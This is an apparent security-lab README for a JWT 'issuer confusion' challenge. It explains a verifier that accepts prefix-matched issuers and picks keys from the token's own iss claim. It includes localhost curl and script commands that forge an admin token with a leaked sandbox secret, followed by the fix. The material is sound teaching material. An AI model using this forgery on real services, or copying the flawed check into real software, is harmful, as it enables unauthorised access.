# Challenge 06: Issuer (iss) confusion

- Category: JWT
- Vulnerable endpoint: `POST /challenges/issuer-confusion/vault`
- Difficulty: intermediate

## What is wrong

The vulnerable verifier accepts any issuer that starts with `https://` and
then picks the verification key from the attacker-controlled `iss` claim.
One of the configured issuers is a partner integration whose sandbox shared
secret is publicly documented. Combined, those two mistakes let anyone mint
tokens that pass the issuer check and the signature check.

## Attack walkthrough (local lab only)

Start the lab:

```bash
uvicorn app:app --port 8000
```

Read the lab's public configuration facts (the sandbox credential leak):

```bash
curl -s http://127.0.0.1:8000/challenges/issuer-confusion/issuer-info
```

Forge a token that claims the partner issuer and is signed with the leaked
sandbox secret:

```bash
FORGED=$(python3 scripts/forge_token.py \
  --secret partner-sandbox-shared-secret-2026 \
  --claim sub=admin --claim role=admin \
  --claim iss=https://partner-sandbox.demo --exp-offset 600)
curl -s -X POST http://127.0.0.1:8000/challenges/issuer-confusion/vault \
  -H "Authorization: Bearer $FORGED"
```

Expected result (vulnerable mode): HTTP 200. The prefix check passes, the
key lookup finds the partner entry, and the signature verifies.

## Secure mode

Restart with `PIAP_SECURE_MODE=1` and repeat. The endpoint returns HTTP 401:
`iss` must equal exactly one configured value and verification always uses
the lab's own key.

## Fix

- Compare `iss` to a single exact configured value per endpoint or tenant.
- Select trust by configuration, never by token contents or string prefixes.
- Treat integration sandbox credentials as production secrets.

## Code pointers

- Vulnerable branch: `app/challenges/issuer_confusion.py` (`vault`).
- Public sandbox facts: same module (`issuer_info`).

## References

- RFC 8725, section 3.2 (issuer validation).
- OAuth 2.0 for Browser-Based Apps, issuer mixing pitfalls.
